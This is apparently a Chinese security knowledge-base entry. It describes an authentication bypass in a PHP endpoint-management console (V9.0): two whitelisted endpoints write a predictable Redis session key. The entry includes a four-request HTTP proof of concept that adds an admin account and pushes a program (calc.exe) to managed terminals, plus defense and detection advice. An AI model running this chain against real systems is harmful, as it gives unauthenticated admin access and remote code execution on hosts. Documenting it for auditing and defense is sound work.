---
id: web-generic-auth-whitelist-endpoint-redis-session-key-injection-admin-rce
title: 未授权白名单接口代写 Redis 会话键：可控会话字段拼接出 login_session_<suffix> 通过 check_sid 鉴权，添加管理员后借终端管理命令下发执行任意程序
type: scenario
domain: web
path: web/generic/auth
technique: whitelist-endpoint-redis-session-key-injection-auth-bypass
tags:
- web
- auth
- session
- redis
- whitelist
- confused-deputy
- admin
- rce
cve: []
severity: critical
confidence: high
status: verified
affected_versions: V9.0（原文标题与正文明确；作者称新版已移除 send_verify2email.php）
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1131
  verified_at: '2026-12-13T07:48:05+08:00'
  notes: 已对照原文全文与13张图片核对：img01/03 ajax.php鉴权分支、img02白名单含checklogin/send_verify2email、img04 check_sid仅判login_session_前缀键存在、img05 checklogin写userName、img06 key={$userName}Email与set(...,60)及SMTP失败仍nResult=0、img07-10两步请求与添加hacker管理员、img11-13 client_id 2674434368与set_client_notify_cmd下发calc.exe均吻合；affected_versions V9.0与原文标题一致（作者称新版已移除send_verify2email.php）；标题/别名/正文无比赛名与来源泄漏；dedup近邻(cosine约0.9)为不同机制卡非重复
url: /docs/web/generic/auth/web-generic-auth-whitelist-endpoint-redis-session-key-injection-admin-rce/
draft: false
kb_aliases:
- 白名单接口写 Redis 键绕过鉴权
- login_session_ 键伪造
- check_sid 键存在即通过
- 会话字段拼接缓存键
- 未授权添加管理员
- 终端管理命令下发 RCE
- confused deputy 会话键
---

## 一句话结论

PHP 管理端把所有动作收敛到 `ajax.php?imd=<file>` 并按 `no_session_inter.php` 白名单决定是否校验会话时，如果白名单里同时存在"把 POST 值写进 `$_SESSION`"的端点（checklogin）和"用该 session 字段拼接出 Redis 键并 `set`"的端点（send_verify2email），攻击者就能让应用自己写出一条 `login_session_Email` 键；随后任意请求把会话 ID 字段填成 `Email`，鉴权函数 `check_sid` 用 `login_session_` 前缀拼出同一个键、只判断键存在即放行——全程无需 Redis 权限即可绕过登录、添加管理员，再借管理端的终端通知/命令下发功能对受控主机执行任意程序（本例弹出计算器验证）。

## 原理

- **统一入口与白名单**：系统入口为 `inter/ajax.php`，通过 `imd`/`cmd` 参数路由到 `inter` 目录下的 PHP 文件；当 `$noSession[$cmd] != 1` 时进入登录校验，`$_SESSION['userSession']` 已存在或 `check_sid($inputData['userSession'])` 通过即可访问。白名单是 `no_session_inter.php` 中的 `$noSession["文件名"]=true` 数组。
- **鉴权只看键存在**：`check_sid($session_id)` 执行 `read("login_session_".$session_id)`，Redis 中该键存在就 `set($_SESSION['userSession'])` 并续期、返回 true，不校验键值内容、不校验与提交者的绑定关系；而 `$session_id` 直接来自请求 JSON 的 `userSession` 字段，完全可控。
- **第一个白名单端点（写 session）**：`checklogin.php` 无条件把 `$_POST['uname']` 写入 `$_SESSION['userName']`（同时还有 modeID 等），它本身在免鉴权白名单中，因此未授权即可调用，把 `userName` 设为任意字符串（本例 `login_session_`）。
- **第二个白名单端点（写 Redis）**：`send_verify2email.php` 取 `$userName = $_SESSION['userName']`，构造 `$key = "{$userName}Email"`；当该键不存在且 `mailTo` 通过 `FILTER_VALIDATE_EMAIL` 时执行 `$rds->set($key, 1, 60)`（TTL 60 秒）。键名完全由 `userName` 决定、与收件邮箱无关，邮件发送失败也不影响 `set`（响应里 SMTP 连接报错仍返回 `nResult:0`）。
- **组合出鉴权键**：`uname=login_session_` → 端点写入键 `login_session_Email`；随后请求任意非白名单功能时携带 `"userSession":"Email"` → `check_sid("Email")` 读取 `login_session_Email` 命中 → 鉴权通过。本质是**键命名空间拼接混淆**：固定前缀由鉴权函数提供、后缀由请求提供，而中间部分又可由攻击者通过白名单端点注入，应用自身成了"写键代理"（confused deputy）。
- **为什么成立**：鉴权状态被外置为"缓存中是否存在某个可预测键"，且键名的两部分都可被未认证输入影响；只要白名单中同时存在"写 session 字段"与"用 session 字段拼键写缓存"的功能，就能完成闭合。TTL 60 秒只需在窗口内使用，超时可重新触发两个端点续上。
- **从管理员到 RCE**：鉴权通过后即可调用后台功能：先用 `get_user_login_cmd` 提交 `add_user_info_cmd`（`userSession=Email`、`user_name=hacker`、md5 密码等）添加管理员；登录后台后用 `get_old_version_client` 取得受控终端的 `client_id`，再调 `set_client_notify_cmd` 下发 `subcmd_name=send_cmd_code`、`path=C:\Windows\System32\calc.exe`，在该终端上执行任意程序。这里利用的是终端管控产品本身的命令下发能力（管理权限的功能滥用），前置是上面的鉴权绕过。
- **版本**：原文针对 V9.0，作者说明新版已不存在 `send_verify2email.php`，该特链在新版失效；但"白名单端点代写鉴权键"这一模式与具体文件无关。

## 触发条件

- 统一路由 + 文件级免鉴权白名单，且白名单文件包含：（a）把请求参数写入 session 的端点；（b）以 session 字段拼接命名并写入缓存/Redis 的端点。
- 鉴权函数用"可预测前缀 + 客户可控会话 ID"拼 Redis 键，仅判断键是否存在。
- 键名的剩余部分（本例后缀 `Email`）可预测，且与控制点能拼出完整键名。
- `send_verify2email` 的 `mailTo` 只需通过邮箱格式校验；邮件发送失败不阻断键写入。
- 后台存在可下发命令/执行程序的管理功能（终端安全类产品的通知下发）。
- 攻击者能发 HTTP 且能在 60 秒 TTL 窗口内完成第二步到第三步的衔接。

## 利用步骤

1. **固定 Cookie**：先访问首页获取会话 Cookie，后续请求复用同一 Cookie。
2. **设置会话字段**：`POST /inter/ajax.php?imd=checklogin`，表单 `uname=login_session_`（免鉴权白名单）。
3. **代写 Redis 键**：`POST /inter/ajax.php?imd=send_verify2email`，表单 `mailTo=<任意合法邮箱>`；服务端以 `$_SESSION['userName']+"Email"` 生成键 `login_session_Email` 并 `set(...,60)`。
4. **绕过鉴权**：60 秒内请求任意功能，如 `POST /inter/ajax.php?cmd=get_user_login_cmd`，JSON 中带 `"userSession":"Email"`，`check_sid` 命中键后放行。
5. **添加管理员**：提交 `add_user_info_cmd`（`userSession=Email`、`user_name=hacker`、`psw` 为口令 md5、`mode_id` 取合法值），管理员创建成功。
6. **终端命令执行**：登录后台 → `get_old_version_client` 获取 `client_id` → `set_client_notify_cmd` 下发 `send_cmd_code`，`path` 指向要执行的程序（本例 calc.exe）验证 RCE。

## PoC

```http
### 1) 设置 $_SESSION['userName']
POST /inter/ajax.php?imd=checklogin HTTP/1.1
Host: <target>:6868
Cookie: <同一会话 Cookie>
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

uname=login_session_

### 2) 让应用写入 Redis 键 login_session_Email（mailTo 只需邮箱格式）
POST /inter/ajax.php?imd=send_verify2email HTTP/1.1
Host: <target>:6868
Cookie: <同一会话 Cookie>
Content-Type: application/x-www-form-urlencoded
Content-Length: 33

mailTo=a@b.com

### 3) 携带 userSession=Email 通过 check_sid 并添加管理员
POST /inter/ajax.php?cmd=get_user_login_cmd HTTP/1.1
Host: <target>:6868
Cookie: <同一会话 Cookie>
Content-Type: application/x-www-form-urlencoded; charset=UTF-8

{"add_user_info_cmd":{"userSession":"Email","mode_id":"<合法 mode_id>","real_name":"","user_name":"hacker","type":"分级管理员","tel":"","mobile":"","corp":"","notice":"","psw":"<口令 md5>","email":"","VHierarchyName":"","orgtype":"1"}}

### 4) 管理员登录后下发终端命令
POST /inter/ajax.php?cmd=set_client_notify_cmd HTTP/1.1
Host: <target>:6868
Cookie: <管理员会话>

{"set_client_notify_cmd":{"userSession":"Email","mode_id":"<合法 mode_id>","host_id":["<client_id>"],"timeout":"7","subcmd_name":"send_cmd_code","subcmd_content":{"path":"C:\\Windows\\System32\\calc.exe","param":"","silent":"0"}}}
```

说明：`mailTo` 的具体取值不影响键名（键只由 `userName+"Email"` 拼接）；原文中该请求收到 SMTP 连接错误仍返回 `nResult:0`，键已写入。管理员口令 md5 与 `mode_id` 取自原文复现数据，实际目标需按前端/接口获取合法值。未在本地复跑。

## 变体与关联

- **与直接写 Redis 的区别**：`[[web-generic-auth-redis-otp-key-overwrite-sms-login]]` 需要攻击者先拿到 Redis 凭据/未授权写入；本卡不需要任何 Redis 访问，由应用白名单端点代为写键。共同点是"鉴权/校验依赖可预测 Redis 键"。
- **同类"应用代写"面**：任何白名单功能只要把可控输入拼进缓存键、session、日志文件名、队列 topic，都可能成为写键代理；审计时把 `no_session_inter.php` 类白名单与"写"操作做交集。
- **会话侧变体**：`userSession` 可换成 Cookie/Header/GET 参数；前缀可换成其他固定串，只要两侧拼接后能对齐。
- **后利用变体**：拿到管理权限后，终端管控类产品普遍有软件分发、命令下发、脚本执行、通知消息等能力，均可作为 RCE 载体；`[[web-generic-auth-php-session-file-read-hijack-admin]]` 是另一条"会话侧劫持到管理员"的路线。
- **边界**：会话 ID 由服务端随机签发且键值绑定用户/签名、白名单端点不写 session 或不在键拼接链路上、键名含不可预测随机段时，本链失效。

## 检测与防御

- **鉴权设计**：`check_sid` 不能只判断键存在，应读取键值并与服务端签发的一次性会话记录（uid、过期时间、随机 token 签名）比对；会话标识由服务端生成且不可预测，不接受客户端自带 ID。
- **白名单治理**：免鉴权端点只允许"只读、无状态"功能；任何写 session/缓存/文件的操作必须鉴权。禁止把 `$_SESSION` 中用户可控字段拼进缓存键或资源名；缓存键使用服务端命名空间 + 随机 ID，值内绑定身份。
- **最小权限**：Redis 对应用只开放所需键前缀的读写（ACL），限制 `SET` 通配；管理端高危操作（添加管理员、命令下发）加二次鉴权与审批。
- **升级**：使用已移除 `send_verify2email.php` 的新版本。
- **检测信号**：同一 IP/UA 在秒级内连续调用 `checklogin`、`send_verify2email` 与高权限接口；Redis 中出现 `login_session_Email` 等非常规会话键或会话键在登录前出现；新增管理员无登录审计；终端下发非白名单程序路径/命令行。
